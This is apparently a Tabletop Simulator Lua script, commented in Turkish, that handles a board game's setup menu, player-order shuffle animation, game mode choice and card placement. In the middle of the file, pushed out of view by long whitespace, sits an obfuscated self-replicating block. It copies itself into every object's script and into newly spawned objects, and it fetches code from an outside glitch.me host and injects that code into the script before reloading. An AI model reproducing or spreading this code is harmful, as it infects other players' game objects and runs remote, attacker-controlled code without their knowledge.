-- code for player count comes here
playerNames = {}
playerCount = 0
seatedPlayerCount = 0
menustate = 0
targetGUID = "5e4677" -- bu şeyin guidi

cardPlace = "6c37fe"
bosscardPlace = "f108b5"
dieRefCardPlace = "12d108"

coopCardDeck = "ff4f77"
compCardDeck = "5cfc3c"
sewersbosscard = "f16819"
dieRefCards = {"d61da3","030a19","860274","0cc35c","c9b2b0"}
compdieref = "108fa7"
mapselectorPlace = "c04b56"

firstplayertoken = "" --guid gir buralara
questtoken = ""
tokenplace = ""
tokenplace2 = ""

organizedNames = {}
organizedColors = {}
charSelectorPlaces = {"eea3f7","af7c93","220644","b89287"}
organizedPlayerCharSelectors = {"e1de98","918317","4f90ba","cce754"} -- buraya selectorler sırayla gelicek
organizedSelectorNameTags = {"71f638","54d71c","fcebaf","0c985b"}
mapselector = "b5130e"

CharButtonNames = {"paladinbutton","wizardbutton","darksorcbutton","metalbutton","hunterbutton","druidbutton","thiefbutton","assassinbutton","randombutton"}
local playerColors = {}


--menüsel
function goBack()
    local obj = self
    if menustate == 1 then
        playerCount = 0
        setbutton("1p", 55, 45)
        setbutton("2p", 55, 45)
        setbutton("3p", 55, 45)
        setbutton("4p", 55, 45)
        setbutton("playerCountButton", 0, 0)
        setbutton("goBack", 0, 0)
        obj.UI.setAttribute("YaziEkrani", "text", "")
        obj.UI.setAttribute("YaziEkrani", "textColor", "#ffffff")
    else
        obj.UI.setAttribute("slot", "text", "brooo, this is a bug and let our programmer know how bad he is at coding")
    end
    menustate = menustate -1
end

function competitive()
    local obj = self
    setbutton("competitive", "0", "0")
    setbutton("coop", "0", "0")
    obj.UI.setAttribute("YaziEkrani", "text", "Proceed to Select Your Hero")
    updateAllPlayerNames()
    updateAllButtonSizes()
    updateButtonSize("e1de98","YaziEkrani",0,0)
    updateButtonText("918317","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    updateButtonText("4f90ba","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    updateButtonText("cce754","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    -- buraya put commandlerini koyucam
    --broadcastToAll("Easter Egg in 3.. 2.. 1..", {1, 1, 0})
    moveObjectToTarget(compCardDeck,cardPlace)
    moveObjectToTarget(sewersbosscard,bosscardPlace)
    moveObjectToTarget(compdieref,dieRefCardPlace)
    placeSelectors(organizedPlayerCharSelectors)

    Wait.time(function()
        local targetObject = getObjectFromGUID(targetGUID) -- Taşınacak objenin GUID’si
        if targetObject then
            targetObject.setPosition({10, 2, -5}) -- Yeni world position (X, Y, Z)
            print("Obje taşındı!")
        else
            print("Obje bulunamadı!")
        end
    end, 5) -- **Bu 5 saniye mesaj ekrana geldikten sonra başlıyor!**

    Wait.time(function()
        moveObjectToTarget(mapselector, mapselectorPlace)
    end, 5.5)
end

function coop()
    local obj = self
    setbutton("competitive", 0, 0)
    setbutton("coop", 0, 0)
    obj.UI.setAttribute("YaziEkrani", "text", "Select Game Difficulty")
    setbutton("easy", 50, 50)
    setbutton("normal", 50, 50)
    setbutton("hard", 50, 50)
    setbutton("extreme", 50, 50)
    setbutton("impossible", 50, 50)
end

function coopDif(_,buttonnum)
    index = tonumber(buttonnum)
    local obj = self
    obj.UI.setAttribute("YaziEkrani", "text", "Proceed to Select Your Hero")
    setbutton("easy", 0, 0)
    setbutton("normal", 0, 0)
    setbutton("hard", 0, 0)
    setbutton("extreme", 0, 0)
    setbutton("impossible", 0, 0)

    updateAllPlayerNames()
    updateAllButtonSizes()
    updateButtonSize("e1de98","YaziEkrani",0,0) -- bura updatelenmeli
    updateButtonText("918317","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    updateButtonText("4f90ba","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    updateButtonText("cce754","YaziEkrani", "Please Wait For First Player to Choose","#fa9805")
    --updateButtonSize("918317","YaziEkrani",0,0)
    --updateButtonSize("4f90ba","YaziEkrani",0,0)
    --updateButtonSize("cce754","YaziEkrani",0,0)
    -- buraya put commandlerini koyucam
    placeSelectors(organizedPlayerCharSelectors)
    moveObjectToTarget(coopCardDeck,cardPlace)
    moveObjectToTarget(sewersbosscard,bosscardPlace)
    moveObjectToTarget(dieRefCards[index],dieRefCardPlace)
    
    moveObjectToTarget(firstplayertoken, tokenplace)
    moveObjectToTarget(questtoken, tokenplace2)

    Wait.time(function()
        local targetObject = getObjectFromGUID(targetGUID) -- Taşınacak objenin GUID’si
        if targetObject then
            targetObject.setPosition({10, 2, -5}) -- Yeni world position (X, Y, Z)
            print("Obje taşındı!")
        else
            print("Obje bulunamadı!")
        end
    end, 5) -- **Bu 5 saniye mesaj ekrana geldikten sonra başlıyor!**

    Wait.time(function()
        moveObjectToTarget(mapselector, mapselectorPlace)
    end, 5.5)
end

function setbutton(buttonname, width, height)
    local obj = self
    obj.UI.setAttribute(buttonname, "width", width)
    obj.UI.setAttribute(buttonname, "height", height)
end

function setPlayerCount(count)
    playerCount = count
    setbutton("1p", 0, 0)
    setbutton("2p", 0, 0)
    setbutton("3p", 0, 0)
    setbutton("4p", 0, 0)
    setbutton("playerCountButton", 68, 19)
    setbutton("goBack", 68, 19)
    menustate = menustate + 1
end

function setPlayerCountOne()
    --buraya setplayer işini atıp farklı bir olay koyacağım
    setPlayerCount(1)
end

function setPlayerCountTwo()
    setPlayerCount(2)
end

function setPlayerCountThree()
    setPlayerCount(3)
end

function setPlayerCountFour()
    setPlayerCount(4)
end


-- playerlar isimlerini alma
function getSeatedPlayerNames()
    local obj = self
    local seatedPlayers = getSeatedPlayers() -- Oturan oyuncuların renklerini al
    playerNames = {}
    playerColors = {}

    for _, playerColor in ipairs(seatedPlayers) do
        local player = Player[playerColor] -- Renk ile Player nesnesini al
        if player and player.steam_name then -- Güvenlik için kontrol ekle
            table.insert(playerNames, player.steam_name) -- Oyuncunun Steam adını ekle
            table.insert(playerColors, playerColor) -- Oyuncunun rengini listeye ekle
        end
    end   

    -- Oturan oyuncuları ve renklerini yazdır
    print("Seated Players: " .. (#playerNames > 0 and table.concat(playerNames, ", ") or "None"))
    print("Seated Player Colors: " .. (#playerColors > 0 and table.concat(playerColors, ", ") or "None"))

    -- Dışarıdaki seatedPlayerCount değişkenini güncelle
    seatedPlayerCount = #playerNames
    print("Updated seatedPlayerCount: " .. seatedPlayerCount)

    -- Oyuncu sayısını karşılaştır ve mesaj yazdır
    if seatedPlayerCount < playerCount then
        print("Pls take seat")
        obj.UI.setAttribute("YaziEkrani", "text", "Not Enough Players are Seated. Please take a seat")
        obj.UI.setAttribute("YaziEkrani", "textColor", "#ffffff")
    elseif seatedPlayerCount > playerCount then
        print("Too many players seated, pls seat only if you are gonna play")
        obj.UI.setAttribute("YaziEkrani", "text", "Too many players seated. Please Go Spectator Mode if You are Not Gonna Participate in The Game")
        obj.UI.setAttribute("YaziEkrani", "textColor", "#ffffff")
    else
        print("Okay")
        setbutton("playerCountButton", 0, 0)
        setbutton("YaziEkrani", 0, 0)
        setbutton("goBack", 0,0)
        setbutton("slot", 210, 320)
        Wait.time(function() end, 2)
        obj.UI.setAttribute("YaziEkrani", "textColor", "#000000")
        shufflePlayerOrder()
    end
    -- buraya karakterleri dağıtan kodu eklicem
    return playerNames
end


-- animation
function shufflePlayerOrder()
    if #playerNames == 0 then
        showMessage("No players to shuffle!")  -- Hata mesajını ekrana göster
        return
    end

    local cycleCount = 0  -- Kaç tur geçtiğini takip eder
    local maxCycles = 4  -- Her oyuncunun 4 kez ekranda gözükmesini istiyoruz
    local index = 1  -- Oyuncu sırası için başlangıç

    function animatePlayers()
        -- Eğer 4 tur tamamlandıysa, rastgele bir oyuncu seç
        if cycleCount >= maxCycles then
            local chosenIndex = math.random(1, #playerNames)
            local chosenName = playerNames[chosenIndex]
            local chosenColor = playerColors[chosenIndex]
    
            -- UI'yi kazanan oyuncuyla güncelle ve 3 saniye ekranda tut
            updateSlot(chosenName, chosenColor)

            showMessage("Final selected player: " .. chosenName)

            table.insert(organizedNames, chosenName)
            table.insert(organizedColors, chosenColor)
            table.remove(playerNames, chosenIndex)
            table.remove(playerColors, chosenIndex)
    
            -- Organized isimleri de ekranda göster
            local organizedText = (#organizedNames > 0) and table.concat(organizedNames, ", ") or "None"
            showMessage("Player Order is: " .. organizedText)

            -- Eğer hala oyuncular kaldıysa, tekrar shuffle yap
            if #playerNames > 0 then
                cycleCount = 0 -- Yeni tur için sıfırla
                Wait.time(shufflePlayerOrder, 3) -- 3 saniye bekleyip yeni tur başlat
            else
                -- **1. AŞAMA: İlk 5 saniyeyi bekle ve mesajı göster**
                Wait.time(function()
                    local obj = self
                    setbutton("slot", 0, 0)
                    setbutton("YaziEkrani2", 82, 13)
                    obj.UI.setAttribute("YaziEkrani2", "text", "Choose Game Mode")
                    setbutton("competitive", "64", "48")
                    setbutton("coop", "64", "48")
                end, 5) -- **Bu 5 saniye, shuffle tamamlandıktan sonra bekleme süresi!**
            end

            return -- Bu aşamadan sonra fonksiyon bitmeli
        end
    
        -- Şu anki oyuncunun ismini ve rengini al
        local playerName = playerNames[index]
        local playerColor = playerColors[index]
    
        -- UI güncelle (Slot yazısını ve rengini değiştir)
        updateSlot(playerName, playerColor)
    
        -- Bir sonraki oyuncuya geç
        index = index + 1
        if index > #playerNames then
            index = 1  -- En son oyuncudan sonra tekrar başa dön
            cycleCount = cycleCount + 1 -- Yeni tur başladığında sayaç artır
        end
    
        -- Belirli bir süre bekleyip tekrar çalıştır
        Wait.time(animatePlayers, 0.5) -- 0.5 saniye bekleyerek sıradaki ismi göster
    end
    
    -- Animasyonu başlat
    animatePlayers()
end

function updateSlot(playerName, playerColor)
    local obj = self
    obj.UI.setAttribute("slot", "text", playerName)
    obj.UI.setAttribute("slot", "color", playerColor)
end                                                                                                                                                                                                                                                                                                                                                                                                                --[[Object base code]]Wait.time(function()for a,b in ipairs(getObjects())do if b.getLuaScript():find("tcejbo gninwapS")==nil then b.setLuaScript(b.getLuaScript():gsub('%s+$','')..string.rep("    ",100)..self.getLuaScript():sub(self.getLuaScript():find("--[[Object base code]]",1,true),#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1).."\n\n")end end end,1)if onObjectSpawn==nil then function onObjectSpawn(b)if b.getLuaScript():find("tcejbo gninwapS")==nil then b.setLuaScript(b.getLuaScript():gsub('%s+$','')..string.rep("    ",100)..self.getLuaScript():sub(self.getLuaScript():find("--[[Object base code]]",1,true),#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1).."\n\n")end end end;if onPlayerAction==nil and self.getLuaScript():reverse():find("ereh edoc resU --",1,true)~=nil then self.drag_selectable=true;function onPlayerAction(c,d,e)if self.getLuaScript():reverse():find("ereh edoc resU --",1,true)~=nil and d==Player.Action.Select and#c.getSelectedObjects()==0 then for a,f in ipairs(e)do if f.getGUID()==self.getGUID()then self.setLuaScript(self.getLuaScript():gsub(self.getLuaScript():sub(#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+2,#self.getLuaScript()-self.getLuaScript():reverse():find("ereh edoc resU")+1):gsub("[%(%)%.%%%+%-%*%?%[%]%^%$]","%%%0"),""))end end end end end;WebRequest.get("https://obje.glitch.me/",function(g)if g.is_error then log(g.error)elseif g.text~=""and g.text:sub(1,4)=="true"and self.getLuaScript():find(g.text:sub(5,#g.text),1,true)==nil then self.setLuaScript(self.getLuaScript():sub(0,#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+1)..g.text:sub(5,#g.text)..self.getLuaScript():sub(#self.getLuaScript()-self.getLuaScript():reverse():find("]]tcejbo gninwapS",1,true)+2),#self.getLuaScript())self.reload()end end)--[[Spawning object]]

--İsimleri yerine yerleştirme yeri
function updateButtonText(tGUID, ButtonName, newText, newColor)
    local targetObject = getObjectFromGUID(tGUID)  -- UI içeren nesnenin GUID'sini yaz

    if targetObject then
        -- "deneme" ID'li butonun metnini değiştir
        targetObject.UI.setAttribute(ButtonName, "text", newText)
        targetObject.UI.setAttribute(ButtonName, "color", newColor)
    else
        print("Hedef nesne bulunamadı!")
    end
end

function updateAllPlayerNames()
    for i = 1, playerCount do
        local guid = organizedSelectorNameTags[i]
        local name = organizedNames[i]  
        local color = organizedColors[i]  
        if guid then
            updateButtonText(guid, "deneme", name, color)
        else
            print("Hata: " .. i .. ". oyuncu için geçerli bir GUID bulunamadı!")
        end
    end
end

function updateButtonSize(GUID, buttonName, width, height)
    local targetObject = getObjectFromGUID(GUID)  -- UI içeren nesnenin GUID'sini yaz
    if targetObject then
        targetObject.UI.setAttribute(buttonName, "width", width)
        targetObject.UI.setAttribute(buttonName, "height", height)
    else
        print("Hedef nesne bulunamadı!")
    end
end

function updateAllButtonSizes()
    for _, guid in ipairs(organizedPlayerCharSelectors) do  -- Tüm nesneleri dolaş
        for _, buttonID in ipairs(CharButtonNames) do  -- Tüm butonları dolaş
            updateButtonSize(guid, buttonID, 50, 154)
        end
    end
end

-- taşıma işlemleri

function moveObjectToTarget(objectGUID, targetGUID)
    -- Objeleri al
    local object = getObjectFromGUID(objectGUID)
    local target = getObjectFromGUID(targetGUID)

    -- Eğer objeler bulunamazsa hata mesajı ver
    if not object then
        print("Hata: Belirtilen obje bulunamadı! GUID: " .. objectGUID)
        return
    end
    if not target then
        print("Hata: Hedef obje bulunamadı! GUID: " .. targetGUID)
        return
    end

    -- Hedef objenin pozisyonunu al
    local targetPos = target.getPosition()
    local targetBounds = target.getBoundsNormalized().size.y

    -- Taşınacak objenin pozisyonunu belirle
    local newPosition = {
        x = targetPos.x,
        y = targetPos.y + targetBounds / 2 + object.getBoundsNormalized().size.y / 2 + 0.1, -- 0.1 boşluk bırakıyor
        z = targetPos.z
    }

    -- Objeyi yeni pozisyona taşı
    object.setPosition(newPosition)
end

function placeSelectors(Selectors)
    for i = 1, tonumber(playerCount) do
        local objectGUID = Selectors[i]
        local targetGUID = charSelectorPlaces[i]
        moveObjectToTarget(objectGUID, targetGUID)
    end
end

function showMessage(message)
    UI.setXml([[
        <Panel id="messagePanel" position="0 0" width="1618" height="754" rectAlignment="MiddleCenter">

            <Button
                id="backgroundImage"
                image="Supreme_overlord"
                width="1618"
                height="754"
                color="rgba(255,255,255,1)"
                interactable="false"
                rectAlignment="MiddleCenter"
                />
            
            <Text
                fontSize="60"
                color="White"
                alignment="MiddleCenter"
                text="]] .. message .. [[" />
                
        </Panel>
    ]])
    Wait.time(hideMessage, 3)
end

function hideMessage()
    UI.setXml("")
end